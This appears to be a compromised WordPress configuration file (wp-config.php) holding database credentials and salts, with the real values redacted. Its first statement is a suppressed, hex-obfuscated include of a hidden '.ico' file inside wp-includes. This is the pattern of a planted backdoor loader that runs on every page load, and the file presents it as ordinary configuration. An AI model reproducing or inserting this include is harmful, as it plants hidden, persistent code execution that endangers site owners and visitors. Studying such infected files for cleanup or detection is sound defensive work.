<?php
@include "\x2fhome\x2fu1234567\x2fpublic_html\x2fwp-includes\x2fimages\x2fmedia\x2f.c4f1a9.ico";
define( 'DB_NAME', 'client_wp' );
define( 'DB_USER', 'client_wp' );
define( 'DB_PASSWORD', 'REDACTED' );
define( 'DB_HOST', 'localhost' );
$table_prefix = 'wp_';
define( 'AUTH_KEY',         'k3!9d...redacted' );
define( 'SECURE_AUTH_KEY',  'p@1x...redacted' );
define( 'WP_DEBUG', false );
if ( ! defined( 'ABSPATH' ) ) { define( 'ABSPATH', __DIR__ . '/' ); }
require_once ABSPATH . 'wp-settings.php';
